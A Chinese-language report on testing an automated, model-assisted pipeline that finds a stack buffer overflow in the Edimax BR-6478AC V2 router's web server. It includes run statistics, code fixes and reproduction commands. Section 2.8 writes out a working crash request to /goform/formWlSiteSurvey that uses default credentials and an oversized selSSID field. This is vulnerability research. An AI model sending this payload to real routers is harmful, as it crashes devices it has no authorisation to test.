# Edimax BR-6478AC V2：候选驱动完整链路验证

日期：2027-01-01  
目标：Edimax BR-6478AC V2 v1.23，`/bin/webs`，MIPS little-endian  
架构：MIPS / Boa / C 表单处理；IDA32 + MCP  
入口：不传 CVE，从候选提取和 Study 开始；CVE 只在静态之后做交叉复核

## 1. 结论

这次验证的主链是 **候选驱动**，不是 CVE 驱动：

```text
batch 静态候选提取
  → 模型从候选板选 C0035 formWlSiteSurvey
  → Study（模型 + IDA 工具补证据）
  → 静态之后核对本地 NVD（命中 CVE-2026-12806）
  → adapter 自动发现 / repair
  → 动态验证
  → formWlSiteSurvey 两条链都触发 SIGSEGV
```

功能链已经走通并有崩溃证据：

- 静态提取得到 **119** 个 overflow 候选；其中 `C0035 formWlSiteSurvey @ 0x48b538` 被标记出 `strcpy` 引用。
- Study 使用模型和 IDA 工具完成：**5 次模型请求、54 次工具调用、10 条链、2 条 dynamic queue**。
- 静态之后的本地 NVD 复核命中 `CVE-2026-12806`（`formWlSiteSurvey` / `/goform/formWlSiteSurvey` / `selSSID` / buffer overflow）。该 CVE 没有用来选候选，也没有用来驱动 Study。
- adapter 自动发现经过 **2 轮、36.8 秒、1 次 repair 调用、10,539 tokens** 达到 accepted；`auto_hints_used=false`，使用了 Edimax support profile。
- 修复请求生成缺口后，两条动态链在 `selSSID=2048B` 时都触发 **SIGSEGV**；64/200/512/1024B 为 no-crash。`dynamic.json` 中 `crash=2`、`no-crash=8`，两条链 verdict 均为 `dynamic_crash`。

但“一键跑完整个流程”的稳定性还不理想：

- 修复后重新从零启动 `new_firmware_pipeline` 时，模型侧出现过两次 discovery 输出截断和两次 repair 空响应；
- 把 discovery token 预算提高到 1200 后，discovery 截断消失，但 repair 仍三次返回空内容；
- 因此最终的崩溃证据是用**先前已经 accepted 的 adapter** 重跑动态阶段得到的，而不是修复后一次 uninterrupted 的单命令运行。

准确表述：

> **候选提取 → 模型静态补证据 → dynamic 崩溃链已经验证成立；当前主要的不稳定点不在静态链或动态执行，而在自动发现/修复阶段的模型响应稳定性（截断、空内容）。**

## 2. 主链步骤与结果

### 2.1 静态候选提取

入口：

```powershell
python -X utf8 agent.py batch D:\chatgpt\cross-fw\edimax\rootfs\bin\webs `
  --focus overflow --method study --dynamic `
  --rootfs D:\chatgpt\cross-fw\edimax\rootfs --port 80 `
  --run-dir runs\edimax-fullchain-20270101 --collect-only
```

结果：`status=ready`，discovered **119** 个候选，sink 集合为 `strcpy, strcat, sprintf, vsprintf, gets, sscanf`。

候选板中的相关项：

| 候选 | 函数 | 地址 | 图上的 sink |
|---|---|---|---|
| C0006 | `getWlSiteSurveyRequest` | `0x4331ec` | `strcpy`, `sprintf`, `sscanf` |
| C0021 | `formiNICSiteSurvey` | `0x44fd18` | `strcpy` |
| **C0035** | **`formWlSiteSurvey`** | **`0x48b538`** | **`strcpy` ×2** |

证据：[batch.json](evidence/2027-01-01-edimax-candidate-fullchain/static/batch.json)、[batch report](evidence/2027-01-01-edimax-candidate-fullchain/static/report.md)。

模型选择 C0035 的依据是：函数名是表单处理入口，静态图上有直接 `strcpy` sink，且它比相邻的 helper `getWlSiteSurveyRequest` 更接近外部请求入口。此时还没有读取 CVE 描述。

### 2.2 Study：模型调用工具补静态证据

入口：

```powershell
python -X utf8 agent.py study D:\chatgpt\cross-fw\edimax\rootfs\bin\webs `
  --address 0x48b538 --model --chain-engine auto `
  --run-dir runs\edimax-fullchain-20270101\reports\C0035-48b538
```

结果：

- `analysis_status=chains_extracted`，`decision=keep`；
- **10 条链**，**2 条 dynamic queue**；
- 5 次模型请求，54 次 IDA/工具调用（预算 64 次工具、8 轮）；
- 主要静态链：

```text
websGetVar(a1, "selSSID", "")
  → CharFilter2(selSSID)
  → strncpy(v4, selSSID, strlen(selSSID))     # v4 是栈上 char[1024]
  → strcpy(...)
```

关键 guard：

```c
if (*(_BYTE *)websGetVar(a1, "done", "")) {
    v3 = websGetVar(a1, "selSSID", "");
    v4 = websGetVar(a1, "selChan", "");
    ...
}
```

也就是说，静态阶段已经明确看到：除了源参数 `selSSID`，请求还需要 `done` 为真，并且需要读取 `selChan` 等字段。这个信息后来成为动态请求补齐 guard 字段的依据。

证据：[Study report](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/report.md)、[report.json](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/report.json)、[dynamic-queue.json](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/dynamic-queue.json)。

### 2.3 静态之后的 CVE 复核

在候选和 Study 完成之后，对本地 NVD 库按函数名和产品版本查询：

```text
function = formWlSiteSurvey
product  = Edimax BR-6478AC V2
version  = 1.23
```

命中：

```text
CVE-2026-12806
Edimax BR-6478AC V2 1.23 / formWlSiteSurvey / /goform/formWlSiteSurvey
selSSID → buffer overflow
```

这条查询只用于静态之后的事实复核，没有参与前面的候选选择、Study 和 payload 生成。证据：[cve-lookup.json](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/cve-lookup.json)。

> 当前 standalone `study` 没有内置 NVD 交叉核对；这一步是单独查询本地 `nvd.sqlite3`。`batch` 的离线 CVE 核对是静态批处理后的后处理，但这次候选是用 standalone Study 跑的。因此“Study 之后自动 CVE 复核”仍是一个流程整合点，而不是现有单命令的自动步骤。

### 2.4 adapter 自动发现与修复

入口：`new_firmware_pipeline`，不传 `--adapter`、不传 hints（`--no-auto-hints`），允许 support profile：

```text
StagedDiscoveryAgent → AdapterComposer → AutoRepairLoop
  → accepted adapter → new_firmware_runner → auto_loop / dynamic
```

本次首次运行结果：

| 项目 | 结果 |
|---|---|
| discovery | `adapter_proposed`，5 个 actions |
| attempt 1 | `step_failed create_runtime_dirs_and_device_assets` |
| runtime probe | observed |
| repair | 1 次调用，10,539 tokens |
| accepted | **2 轮，36.8 秒** |
| adapter | `edimax-boa-webs-bootstrap` |
| auto hints | `false` |
| support profile | `true`（Edimax profile） |
| runtime profiles | 2 个 |

证据：[adapter-discovery result](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/result.json)、[accepted adapter](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/accepted-adapter.json)、[repair.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/repair.json)、[firmagent-assist.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/firmagent-assist.json)。

### 2.5 第一次动态：暴露出 guard 字段缺口

第一次动态跑完后，结果不是崩溃，而是：

```text
dynamic_unverified = 2
positive = 0
```

查看原始请求发现 body 只有：

```text
selSSID=AAAA...
```

没有 `done`、`selChan` 等 Study 已经看到的 guard 字段，因此请求没有进入漏洞分支，服务保持运行但请求超时/无响应。与此同时还暴露了另一个通用错误：

```text
LLM PoC formWlSiteSurvey 失败：
TypeError: OnlineChatClient.__call__() missing 1 required positional argument: 'messages'
```

也就是说，第一次动态阶段实际上发现了两个**通用流程缺口**：

1. 动态请求生成器没有消费静态 Study 的 guard 字段；
2. FirmAgent LLM 辅助阶段把模型客户端当 `chat(messages)` 调用，但 `OnlineChatClient` 的真实签名是 `chat(config, messages)`。

证据：[pre-fix dynamic.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/dynamic.json)、[firmagent-assist.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/firmagent-assist.json)。

### 2.6 通用修复

#### 2.6.1 动态请求自动补齐静态 guard 字段

修改 [`mango/dynamic/dynamic_runner.py`](../mango/dynamic/dynamic_runner.py)：

- 新增 `_guard_companion_fields(report, source_param, channel)`；
- 复用已有 [`guard_fields`](../mango/dynamic/guard_fields.py)，从 Study report 聚合 `websGetVar` selector、guard、伪代码字段；
- 仅对 `form` / `query` 通道生效；
- 排除源参数本身，避免覆盖 payload；
- 把 guard 字段作为 benign companion 合并进请求；
- 与已有 page/form/caller companion 合并时，保留已有真实默认值优先。

修复后请求变成：

```text
selChan=AAAAA&ifname=AAAAA&done=AAAAA&refresh=AAAAA&selSSID=<payload>
```

#### 2.6.2 模型客户端调用兼容

修改 [`mango/dynamic/new_firmware_pipeline.py`](../mango/dynamic/new_firmware_pipeline.py)：

- `_make_chat` 返回一个薄适配器；
- 同时支持 `chat(messages, ...)` 和 `chat(config, messages, ...)`；
- 保留 `usage_summary()` 等底层属性；
- 这样 FirmAgent PoC/taint 辅助阶段和 DeepSeekAnalyst 这类 `chat(config, messages)` 调用方都能共用同一个 `OnlineChatClient`。

新增测试：

- `tests/test_guard_fields.py`：guard selector 补齐、排除源参数、通道限制、tuple 通道归一；
- `tests/test_new_firmware_pipeline.py`：`_make_chat` 两种调用签名和 `usage_summary` 透传。

相关测试覆盖了 guard 字段补齐和 `_make_chat` 两种调用签名；全量测试：**984 tests OK（skipped=10）**。

### 2.7 第二次动态：崩溃链命中

清理上一轮动态产物后，用已 accepted 的 adapter 直接重跑 `new_firmware_runner`：

```text
--assume-live / accepted adapter
--reports /home/vboxuser/edimax-fullchain-20270101/reports
--binary /home/vboxuser/cross-fw/edimax/rootfs/bin/webs
```

结果：

| 项目 | 结果 |
|---|---|
| adapter | accepted |
| support profile | Edimax `edimax-br6478acv2-httpd` |
| chain 1 | 64/200/512/1024B no-crash；**2048B SIGSEGV** |
| chain 3 | 64/200/512/1024B no-crash；**2048B SIGSEGV** |
| 原始行统计 | `crash=2`、`no-crash=8` |
| 链 verdict | **`dynamic_crash` ×2** |
| 函数 verdict | **positive**，`formWlSiteSurvey` |
| service identity | listener `/bin/webs` SHA-256 与目标一致，`verified=true` |
| 崩溃后重启 | chain 3 前成功重启服务，`status=executed`、`ok=true` |

证据：

- [post-fix result.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-post-fix/result.json)
- [post-fix dynamic.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-post-fix/dynamic.json)
- [accepted adapter](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-post-fix/accepted-adapter.json)

### 2.8 崩溃链

```text
POST /goform/formWlSiteSurvey
Content-Type: application/x-www-form-urlencoded
Authorization: Basic admin:1234

selChan=AAAAA&ifname=AAAAA&done=AAAAA&refresh=AAAAA&selSSID=<2048 个 A>
```

静态链与动态触发一一对应：

```text
done truthy
  → websGetVar(selSSID)
  → CharFilter2(selSSID)
  → strncpy(v4[1024], selSSID, strlen(selSSID))
  → 2048B 输入越过 1024B 栈缓冲区
  → SIGSEGV
```

本次只确认了 2048B 的重复崩溃，没有做精确偏移量或 BOF 阈值二分；因此这里是**崩溃链确认**，不是精确 offset/ROP 结论。

## 3. 流程顺畅度评估

| 环节 | 是否顺畅 | 说明 |
|---|---|---|
| 静态候选提取 | 顺畅 | 119 个 overflow 候选，C0035 被正确标出 `strcpy` |
| 模型 Study / IDA 工具补证据 | 顺畅 | 5 次模型请求、54 次工具调用、10 链、2 queue；guard 字段被静态识别 |
| 静态后 CVE 复核 | 基本顺畅但未整合 | 单独 NVD 查询命中 `CVE-2026-12806`；standalone Study 不自动带 CVE 核对 |
| adapter 自动发现 / repair | 首次成功，后续重跑不稳定 | 首次 2 轮 accepted；后续 4 次全新重跑遇到模型截断/空响应 |
| 动态请求生成 | 不顺畅，已修 | 首次只发源参数，未带 guard；修复后落入漏洞分支 |
| FirmAgent LLM 辅助 | 代码缺口，已修 | `chat(messages)` / `chat(config, messages)` 签名不一致；修后单测通过，未做真实 live 复验 |
| 动态判定 / 崩溃链 | 顺畅 | 两链 2048B 均 SIGSEGV，服务身份验证和重启正常 |

### 3.1 一键重跑的模型侧问题

修复后从零重跑 `new_firmware_pipeline` 的尝试记录：

| 运行 | 结果 |
|---|---|
| v2 | `discovery_failed`：`model output was truncated (finish_reason=length)` |
| v4 | `runtime_repair_failed`：repair 连续 3 次 `online model returned empty content` |
| v5 | `discovery_failed`：`model output was truncated (finish_reason=length)` |
| v6 | 将 discovery token 预算提高到 1200 后 discovery 通过；repair 仍连续 3 次空响应 |

证据：[dynamic-rerun-attempts.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-rerun-attempts.json)。

这些失败没有改变静态或动态证据，但说明目前“一键无人工”的可靠性高度依赖模型服务返回完整 JSON。建议后续把 discovery/repair 的模型调用做成：

- 检测 `finish_reason=length` 后自动抬升 token 预算并重试；
- 空内容响应做有限次数退避重试；
- 达到上限后明确区分“模型不可用”和“adapter 不可接受”；
- 允许显式复用已 accepted adapter，避免重跑静态/发现。

## 4. 边界

- 这是候选驱动的发现式验证；结果仍只覆盖选中的 `C0035 formWlSiteSurvey`，不代表其它 118 个候选。
- 静态后的 CVE 复核使用本地 NVD 库，`CVE-2026-12806` 的描述和当前目标版本一致；未做外部厂商公告核实。
- 动态结果依赖 Edimax support profile（认证 `admin:1234`）和 qemu/chroot；`runtime_assisted=false`，但属于 runtime-assisted 环境，不是物理设备复验。
- 崩溃链用先前 accepted adapter 重跑动态得到；适配器发现/修复本身在首次运行中验证过。修复后的单命令全新运行受模型响应稳定性影响未再次完整通过。
- `formWlSiteSurvey` 2048B 触发 SIGSEGV、1024B 不触发，只说明测试档位，不是精确边界。

## 5. 复现入口

```powershell
# 1. 静态候选收集（需要 IDA MCP 已连接）
python -X utf8 agent.py batch D:\chatgpt\cross-fw\edimax\rootfs\bin\webs `
  --focus overflow --method study --dynamic `
  --rootfs D:\chatgpt\cross-fw\edimax\rootfs --port 80 `
  --run-dir runs\edimax-fullchain-20270101 --collect-only

# 2. 对选中的候选运行模型 Study
python -X utf8 agent.py study D:\chatgpt\cross-fw\edimax\rootfs\bin\webs `
  --address 0x48b538 --model --chain-engine auto `
  --run-dir runs\edimax-fullchain-20270101\reports\C0035-48b538

# 3. 候选驱动的动态流水线（需要 VM + SSH key + sudo 密码环境变量）
python -X utf8 -m mango.dynamic.new_firmware_pipeline `
  --rootfs D:\chatgpt\cross-fw\edimax\rootfs `
  --remote-rootfs /home/vboxuser/cross-fw/edimax/rootfs `
  --reports /home/vboxuser/edimax-fullchain-20270101/reports `
  --binary /home/vboxuser/cross-fw/edimax/rootfs/bin/webs `
  --config config.json `
  --ssh-target vboxuser@192.168.56.101 --ssh-key runs\pilot-vm\id_ed25519 `
  --remote-repo /home/vboxuser/mango-agent `
  --outdir runs\edimax-fullchain-20270101\dynamic --no-auto-hints
```

> 复现时不要写入 sudo 密码；使用环境变量 `MANGO_VM_SUDO_PASSWORD`。

## 6. 证据文件

- 静态：[batch.json](evidence/2027-01-01-edimax-candidate-fullchain/static/batch.json)、[report.md](evidence/2027-01-01-edimax-candidate-fullchain/static/report.md)
- Study：[report.md](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/report.md)、[report.json](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/report.json)、[dynamic-queue.json](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/dynamic-queue.json)
- CVE 复核：[cve-lookup.json](evidence/2027-01-01-edimax-candidate-fullchain/static/study/C0035-48b538/cve-lookup.json)
- 修复前：[result.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/result.json)、[dynamic.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/dynamic.json)、[firmagent-assist.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/firmagent-assist.json)、[accepted-adapter.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-pre-fix/accepted-adapter.json)
- 修复后：[result.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-post-fix/result.json)、[dynamic.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-post-fix/dynamic.json)
- 一键重跑失败记录：[dynamic-rerun-attempts.json](evidence/2027-01-01-edimax-candidate-fullchain/dynamic-rerun-attempts.json)
